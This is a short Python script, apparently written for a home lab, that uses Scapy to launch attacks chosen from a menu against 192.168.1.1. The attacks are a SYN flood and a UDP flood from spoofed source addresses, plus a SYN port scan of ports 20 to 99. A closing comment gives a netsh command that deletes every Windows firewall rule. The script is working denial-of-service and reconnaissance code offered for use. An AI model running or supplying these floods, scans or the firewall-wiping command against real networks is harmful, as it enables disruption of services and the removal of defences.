import sys
from scapy.layers.inet import IP, TCP, UDP
from scapy.packet import Raw
from scapy.sendrecv import send

TARGET_IP = "192.168.1.1"

# זהויות שונות לכל סוג של תוקף
IP_SYN_ATTACKER = "5.5.5.1"
IP_SCAN_ATTACKER = "5.5.5.2"
IP_UDP_ATTACKER = "5.5.5.3"

def start_syn_flood():
    print(f"\n[!!!] Starting SYN Flood from {IP_SYN_ATTACKER} -> {TARGET_IP}:443")
    packet = IP(src=IP_SYN_ATTACKER, dst=TARGET_IP) / TCP(dport=443, flags="S")
    send(packet, count=2000, verbose=0)
    print(f"[V] SYN Flood Finished.")

def start_port_scan():
    print(f"\n[!!!] Starting Port Scan from {IP_SCAN_ATTACKER} -> {TARGET_IP}...")
    pkt_list = []
    for port in range(20, 100):
        packet = IP(src=IP_SCAN_ATTACKER, dst=TARGET_IP) / TCP(dport=port, flags="S")
        pkt_list.append(packet)
    send(pkt_list, verbose=0)
    print(f"[V] Port Scan Finished.")

def start_udp_flood():
    print(f"\n[!!!] Starting UDP Flood from {IP_UDP_ATTACKER} -> {TARGET_IP}:8080")
    packet = IP(src=IP_UDP_ATTACKER, dst=TARGET_IP) / UDP(dport=8080) / Raw(load="X" * 50)
    send(packet, count=10000, verbose=0)
    print(f"[V] UDP Flood Finished.")

if __name__ == "__main__":
    print("1. SYN Flood\n2. Port Scan\n3. UDP Flood")
    c = input("> ")
    if c == '1':
        start_syn_flood()
    elif c == '2':
        start_port_scan()
    elif c == '3':
        start_udp_flood()


#netsh advfirewall firewall delete rule name=all profile=any                 לאיפוס FIREWALL